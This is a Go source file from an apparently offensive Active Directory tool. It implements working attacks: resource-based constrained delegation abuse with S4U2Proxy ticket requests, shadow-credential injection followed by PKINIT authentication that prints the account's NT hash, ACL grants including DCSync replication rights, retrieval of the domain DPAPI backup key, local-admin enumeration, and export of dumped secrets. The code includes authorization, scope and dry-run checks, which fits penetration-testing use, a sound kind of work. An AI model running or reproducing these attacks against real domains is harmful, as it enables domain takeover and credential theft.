package adops

import (
	"crypto/x509"
	"encoding/base64"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"

	"github.com/Ganron007/AD-IOE/internal/adapters/acl"
	aclmodify "github.com/Ganron007/AD-IOE/internal/adapters/acl/modify"
	"github.com/Ganron007/AD-IOE/internal/adapters/kerberos"
	"github.com/Ganron007/AD-IOE/internal/adapters/keycred"
	"github.com/Ganron007/AD-IOE/internal/adapters/keycred/compose"
	"github.com/Ganron007/AD-IOE/internal/adapters/rpc"
	"github.com/Ganron007/AD-IOE/internal/cli"
	"github.com/Ganron007/AD-IOE/internal/core/fsutil"
	"github.com/Ganron007/AD-IOE/internal/core/model"
	"github.com/Ganron007/AD-IOE/internal/core/policy"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/packs/operate/internal/oprun"
)

type rbcdDirectory interface {
	ReadRBCD(dn string) ([]string, error)
	WriteRBCD(dn string, sids ...string) error
	ClearRBCD(dn string) error
}

var (
	s4u2ProxyTicket = kerberos.S4U2ProxyTicket
	pkinitGetTGT    = kerberos.PKINITGetTGT
)

func runRBCDExploit(client rbcdDirectory, c common, dn string, allowed []string, spn, impersonate, out string, stdout io.Writer) (summary string, artifacts []string, retErr error) {
	original, err := client.ReadRBCD(dn)
	if err != nil {
		return "", nil, err
	}
	if err := client.WriteRBCD(dn, allowed...); err != nil {
		return "", nil, err
	}
	defer func() {
		var restoreErr error
		if len(original) == 0 {
			restoreErr = client.ClearRBCD(dn)
		} else {
			restoreErr = client.WriteRBCD(dn, original...)
		}
		if restoreErr != nil {
			restoreWrapped := fmt.Errorf("restore RBCD: %w", restoreErr)
			if retErr == nil {
				retErr = fmt.Errorf("rbcd exploit succeeded but restoring the original RBCD descriptor failed: %w", restoreErr)
			} else {
				retErr = errors.Join(retErr, restoreWrapped)
			}
		}
	}()
	realm := strings.ToUpper(strings.TrimSpace(c.auth.Domain))
	kopts := kerberosOptionsFromAuth(c.auth, realm, strings.TrimSpace(c.auth.DC))
	kopts.PreferRC4 = c.preferRC4
	msg, raw, err := s4u2ProxyTicket(kopts, impersonate, realm, spn)
	if err != nil {
		return "", nil, err
	}
	if strings.TrimSpace(out) != "" {
		if err := fsutil.WriteFileAtomic0600(out, raw); err != nil {
			return "", nil, fmt.Errorf("write service ticket: %w", err)
		}
		artifacts = append(artifacts, out)
	}
	return msg, artifacts, nil
}

func runShadowCredAuth(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		fmt.Fprintln(stderr, "error: shadowcred requires add or auth")
		return cli.ExitUsage
	}
	action := strings.ToLower(args[0])
	if action != "add" && action != "auth" {
		fmt.Fprintf(stderr, "error: unknown shadowcred action %q (valid: add, auth, list, remove)\n", args[0])
		return cli.ExitUsage
	}
	fs := newFlagSet("shadowcred "+action, "usage: adioe-adops shadowcred add|auth [flags] --target <DN>", stderr)
	var c common
	registerCommon(fs, &c)
	target := fs.String("target", "", "target object DN")
	account := fs.String("account", "", "target SAM account name (add/auth; default CN from --target)")
	certOut := fs.String("cert-out", "", "write certificate PEM to this file (add)")
	keyOut := fs.String("key-out", "", "write private key PEM to this file (add)")
	certPath := fs.String("cert", "", "certificate PEM (auth)")
	keyPath := fs.String("key", "", "private key PEM (auth)")
	if err := cli.ParseInterspersed(fs, args[1:]); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" || strings.TrimSpace(*target) == "" {
		fmt.Fprintln(stderr, "error: --dc and --target are required")
		return cli.ExitUsage
	}
	if action == "add" && ((strings.TrimSpace(*certOut) == "") != (strings.TrimSpace(*keyOut) == "")) {
		fmt.Fprintln(stderr, "error: --cert-out and --key-out must be supplied together")
		return cli.ExitUsage
	}
	if action == "auth" && (strings.TrimSpace(*certPath) == "" || strings.TrimSpace(*keyPath) == "") {
		fmt.Fprintln(stderr, "error: --cert and --key are required for shadowcred auth")
		return cli.ExitUsage
	}
	accountName := strings.TrimSpace(*account)
	if accountName == "" {
		accountName = samFromDN(*target)
	}
	if accountName == "" {
		fmt.Fprintln(stderr, "error: --account is required when the target DN has no CN")
		return cli.ExitUsage
	}
	dn, kdc := *target, strings.TrimSpace(c.auth.DC)
	var endpoints []policy.Endpoint
	if action == "auth" {
		endpoints = policy.KerberosKDCEndpoints(logicalKDCHost(c.auth, kdc), nil)
	} else {
		endpoints = []policy.Endpoint{c.ldapEndpoint()}
		if c.auth.Kerberos {
			endpoints = append(endpoints, policy.KerberosKDCEndpoints(logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))...)
		}
	}
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.shadowcred."+action, "Shadow credential "+action, "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Targets: []string{kdc}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		realm := strings.ToUpper(strings.TrimSpace(c.auth.Domain))
		if action == "auth" {
			if err := parseCertificatePEM(*certPath); err != nil {
				return "", nil, fmt.Errorf("validate certificate: %w", err)
			}
			binding, berr := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, kdc), nil)
			if berr != nil {
				return "", nil, berr
			}
			hash, err := pkinitGetTGT(kerberos.PKINITOptions{
				Username: accountName, Realm: realm, KDC: binding.Home, CertPath: *certPath, KeyPath: *keyPath, OutCCache: c.auth.CCache,
				KDCCertPath: c.auth.PKINITKDCCert, KDCAnchorPaths: []string(c.auth.PKINITCAs), InsecureSkipKDCVerification: c.auth.PKINITInsecure,
			})
			if err != nil {
				return "", nil, err
			}
			fmt.Fprintf(stdout, "nt_hash: %s\n", hash)
			var artifacts []string
			if c.auth.CCache != "" {
				artifacts = append(artifacts, c.auth.CCache)
			}
			if cli.ActiveGlobal().SaveSecrets {
				vaultArtifacts, verr := saveShadowCredAuthSecrets(w, hash, c.auth.CCache, stderr)
				if verr != nil {
					return "", artifacts, verr
				}
				artifacts = append(artifacts, vaultArtifacts...)
			}
			return fmt.Sprintf("PKINIT authentication completed for %s", accountName), artifacts, nil
		}

		client, err := c.connectLDAPPinned(approved)
		if err != nil {
			return "", nil, err
		}
		defer client.Close()
		priv, cngBlob, err := compose.NewCNGRSAKey(2048)
		if err != nil {
			return "", nil, err
		}
		value, err := compose.ComposeForComputer(dn, cngBlob)
		if err != nil {
			return "", nil, err
		}
		if err := client.AddKeyCredentialLink(dn, value); err != nil {
			return "", nil, err
		}
		certDER, keyPEM, err := kerberos.SelfSignedCertificate(priv, accountName, realm)
		if err != nil {
			return "", nil, err
		}
		if *certOut != "" {
			if err := kerberos.WriteCertificateFiles(*certOut, *keyOut, certDER, keyPEM); err != nil {
				return "", nil, err
			}
			return fmt.Sprintf("shadow credential added for %s (certificate/key written)", dn), []string{*certOut, *keyOut}, nil
		}
		// Explicit stdout export only; never included in the audit summary.
		_, _ = stdout.Write(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: certDER}))
		_, _ = stdout.Write(keyPEM)
		return fmt.Sprintf("shadow credential added for %s (certificate/key printed to stdout)", dn), nil, nil
	})
}

func runACLOps(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		fmt.Fprintln(stderr, "error: acl requires grant, remove or exploit")
		return cli.ExitUsage
	}
	action := strings.ToLower(args[0])
	switch action {
	case "grant", "remove", "exploit":
	default:
		fmt.Fprintf(stderr, "error: unknown acl action %q (valid: grant, remove, exploit)\n", args[0])
		return cli.ExitUsage
	}
	fs := newFlagSet("acl "+action, "usage: adioe-adops acl grant|remove|exploit [flags] --target <DN> --sid <SID> --right <right>", stderr)
	var c common
	registerCommon(fs, &c)
	target := fs.String("target", "", "target object DN")
	sid := fs.String("sid", "", "trustee SID")
	var rights cli.StringList
	fs.Var(&rights, "right", "right name (repeatable; grant/exploit)")
	extGUID := fs.String("extended-right", "", "extended right GUID (grant/exploit)")
	if err := cli.ParseInterspersed(fs, args[1:]); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" || strings.TrimSpace(*target) == "" || strings.TrimSpace(*sid) == "" {
		fmt.Fprintln(stderr, "error: --dc, --target and --sid are required")
		return cli.ExitUsage
	}
	if action != "remove" && len(rights) == 0 {
		fmt.Fprintln(stderr, "error: at least one --right is required")
		return cli.ExitUsage
	}
	mutation, risk := model.MutationWrite, "high"
	confirmed := false
	if action == "remove" {
		mutation, risk, confirmed = model.MutationDestructive, "high", true
	}
	mask := uint32(0)
	ext := strings.TrimSpace(*extGUID)
	dcsync := false
	for _, raw := range rights {
		for _, part := range strings.Split(raw, ",") {
			if strings.EqualFold(strings.TrimSpace(part), "dcsync") {
				dcsync = true
			}
		}
	}
	if action != "remove" {
		var err error
		mask, err = aclmodify.RightsMask([]string(rights)...)
		if err != nil {
			fmt.Fprintf(stderr, "error: %v\n", err)
			return cli.ExitUsage
		}
		if ext != "" {
			mask |= 0x00000100 // control access / extended right
		}
		if mask&0x00000100 != 0 && ext == "" && !dcsync {
			fmt.Fprintln(stderr, "error: an extended-right/control-access grant requires --extended-right <GUID>")
			return cli.ExitUsage
		}
	}
	kdc, dn, trustee := strings.TrimSpace(c.auth.DC), *target, *sid
	endpoints := []policy.Endpoint{c.ldapEndpoint()}
	endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, kdc)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.acl."+action, "AD ACL "+action, risk, mutation),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Confirmed: confirmed && c.confirmed, Targets: []string{kdc}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		client, err := c.connectLDAPPinned(approved)
		if err != nil {
			return "", nil, err
		}
		defer client.Close()
		switch action {
		case "grant", "exploit":
			exts := []string{ext}
			if dcsync && ext == "" {
				exts = []string{acl.GUIDReplicationGetChanges, acl.GUIDReplicationGetChangesAll}
			}
			for _, g := range exts {
				if _, err := client.ModifyDACL(dn, &aclmodify.ACETemplate{TrusteeSID: trustee, Mask: mask, ExtendedRightGUID: g}, nil); err != nil {
					return "", nil, err
				}
			}
			sd, err := client.GetSecurityDescriptor(dn)
			if err != nil {
				return "", nil, err
			}
			for _, wantExt := range exts {
				found := false
				for _, ace := range sd.DACL {
					if ace.TrusteeSID == trustee && ace.Mask&mask == mask && (wantExt == "" || strings.EqualFold(ace.ExtendedRightGUID, wantExt)) {
						found = true
						break
					}
				}
				if !found {
					return "", nil, fmt.Errorf("ACL write completed but the expected ACE was not readable back")
				}
			}
			return fmt.Sprintf("ACL %s verified for %s on %s", action, trustee, dn), nil, nil
		default:
			removeMask := mask
			_, err := client.ModifyDACL(dn, nil, func(ace acl.ACE) bool {
				if ace.TrusteeSID != trustee || !acl.ACEIsAllow(ace.TypeValue) {
					return false
				}
				if ext != "" && !strings.EqualFold(ace.ExtendedRightGUID, ext) {
					return false
				}
				return removeMask == 0 || ace.Mask&removeMask != 0
			})
			if err != nil {
				return "", nil, err
			}
			return fmt.Sprintf("ACL entries removed for %s on %s", trustee, dn), nil, nil
		}
	})
}

func runBackupKey(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("backupkey", "usage: adioe-adops backupkey [flags] [--out <file>]", stderr)
	var c common
	registerCommon(fs, &c)
	out := fs.String("out", "", "write raw backup-key material to file (0600)")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc is required")
		return cli.ExitUsage
	}
	kdc := strings.TrimSpace(c.auth.DC)
	opts := hostOpsFromAuth(c.auth, kdc)
	endpoints := []policy.Endpoint{endpointFor(kdc, 0, 445)}
	endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, kdc)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.backupkey", "Retrieve the domain DPAPI backup key via MS-BKRP", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Targets: []string{kdc}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		pinned, ok := policy.FirstApprovedEndpoint(approved, kdc, 445)
		if !ok {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned endpoint")
		}
		opts.Host = pinned.DialHost()
		if c.auth.Kerberos {
			binding, berr := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))
			if berr != nil {
				return "", nil, berr
			}
			opts.KDC = binding.Home
			opts.RealmKDCs = binding.Realms
		}
		raw, err := rpc.RetrieveBackupKey(opts)
		if err != nil {
			return "", nil, err
		}
		if *out != "" {
			if err := fsutil.WriteFileAtomic0600(*out, raw); err != nil {
				return "", nil, err
			}
		}
		fmt.Fprintf(stdout, "backup_key_base64: %s\n", base64.StdEncoding.EncodeToString(raw))
		if *out != "" {
			return "domain backup key retrieved (raw material written)", []string{*out}, nil
		}
		return "domain backup key retrieved (base64 printed to stdout)", nil, nil
	})
}

func runAccountOps(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		fmt.Fprintln(stderr, "error: account requires local-admins or alias-members")
		return cli.ExitUsage
	}
	action := strings.ToLower(args[0])
	if action != "local-admins" && action != "alias-members" {
		fmt.Fprintf(stderr, "error: unknown account action %q (valid: local-admins, alias-members)\n", args[0])
		return cli.ExitUsage
	}
	fs := newFlagSet("account "+action, "usage: adioe-adops account local-admins|alias-members [flags]", stderr)
	var c common
	registerCommon(fs, &c)
	host := fs.String("host", "", "target host (default --dc)")
	rid := fs.Uint("rid", 544, "alias RID for alias-members")
	if err := cli.ParseInterspersed(fs, args[1:]); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc is required")
		return cli.ExitUsage
	}
	target := strings.TrimSpace(*host)
	if target == "" {
		target = strings.TrimSpace(c.auth.DC)
	}
	aliasRID := uint32(544)
	if action == "alias-members" {
		aliasRID = uint32(*rid)
	}
	opts := hostOpsFromAuth(c.auth, target)
	endpoints := []policy.Endpoint{endpointFor(target, 0, 445)}
	endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, target)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.account."+action, "Enumerate local account/alias membership via SAMR", "medium", model.MutationRead),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Targets: []string{target}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		pinned, ok := policy.FirstApprovedEndpoint(approved, target, 445)
		if !ok {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned endpoint")
		}
		opts.Host = pinned.DialHost()
		if c.auth.Kerberos {
			binding, berr := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, target), authRealmKDCs(c.auth))
			if berr != nil {
				return "", nil, berr
			}
			opts.KDC = binding.Home
			opts.RealmKDCs = binding.Realms
		}
		sids, err := rpc.LocalAliasMembers(opts, aliasRID)
		if err != nil {
			return "", nil, err
		}
		if c.asJSON {
			_ = cli.WriteJSON(stdout, sids)
		} else {
			for _, sid := range sids {
				fmt.Fprintln(stdout, sid)
			}
		}
		return fmt.Sprintf("%d member(s) returned for alias RID %d on %s", len(sids), aliasRID, target), nil, nil
	})
}

func runExportSecrets(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("export-secrets", "usage: adioe-adops export-secrets [flags] --input <secretsdump-file> [--out <file>]", stderr)
	var c common
	registerCommon(fs, &c)
	input := fs.String("input", "", "input secretsdump-format file")
	out := fs.String("out", "", "output file (default <workspace>/exports/secrets.txt)")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(*input) == "" {
		fmt.Fprintln(stderr, "error: --input is required")
		return cli.ExitUsage
	}
	// Local export: engagement + authorization are required, but there is no
	// remote target and therefore no host scope match.
	cap := capability("operate.adops.export-secrets", "Export secretsdump-format secrets to a 0600 file", "high", model.MutationRead)
	cap.RequiresScope = false
	return oprun.ExecutePinned(oprun.Spec{
		Capability: cap, WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		data, err := os.ReadFile(*input)
		if err != nil {
			return "", nil, fmt.Errorf("read secrets input: %w", err)
		}
		lines := strings.Split(strings.ReplaceAll(string(data), "\r\n", "\n"), "\n")
		var cleaned []string
		for _, line := range lines {
			line = strings.TrimSpace(line)
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			if strings.Count(line, ":") < 5 || strings.ContainsRune(line, '\x00') {
				return "", nil, fmt.Errorf("input is not secretsdump format")
			}
			cleaned = append(cleaned, line)
		}
		if len(cleaned) == 0 {
			return "", nil, fmt.Errorf("no secretsdump records found")
		}
		output := *out
		if output == "" {
			output = filepath.Join(w.Path(), "exports", "secrets.txt")
		}
		if err := os.MkdirAll(filepath.Dir(output), 0o700); err != nil {
			return "", nil, err
		}
		payload := []byte(strings.Join(cleaned, "\n") + "\n")
		if err := fsutil.WriteFileAtomic0600(output, payload); err != nil {
			return "", nil, err
		}
		if err := os.Chmod(output, 0o600); err != nil {
			return "", nil, err
		}
		artifacts := []string{output}
		if cli.ActiveGlobal().SaveSecrets {
			vaultPath, verr := cli.SaveVaultSecrets(w, map[string][]byte{"adops/export-secrets": payload}, stderr)
			if verr != nil {
				return "", nil, fmt.Errorf("vault: %w", verr)
			}
			artifacts = append(artifacts, vaultPath)
		}
		return fmt.Sprintf("%d secret record(s) exported", len(cleaned)), artifacts, nil
	})
}

func keepKeyCredentialExcept(identifier string) func([]byte) bool {
	identifier = strings.TrimSpace(identifier)
	if identifier == "" {
		return func([]byte) bool { return false }
	}
	return func(raw []byte) bool {
		cred, err := keycred.ParseBinary(raw)
		if err != nil {
			return true // conservatively retain malformed entries
		}
		return !strings.EqualFold(cred.Identifier, identifier)
	}
}

func samFromDN(dn string) string {
	dn = strings.TrimSpace(dn)
	if i := strings.Index(dn, ","); i >= 0 {
		dn = dn[:i]
	}
	if i := strings.IndexByte(dn, '='); i >= 0 {
		return strings.TrimSpace(dn[i+1:])
	}
	return ""
}

// ParseCertificatePEM validates a PEM client certificate before a PKINIT
// workflow. Kept here to make malformed user input fail before network I/O.
func parseCertificatePEM(path string) error {
	b, err := os.ReadFile(path)
	if err != nil {
		return err
	}
	block, _ := pem.Decode(b)
	if block == nil {
		return fmt.Errorf("certificate PEM decode failed")
	}
	_, err = x509.ParseCertificate(block.Bytes)
	return err
}
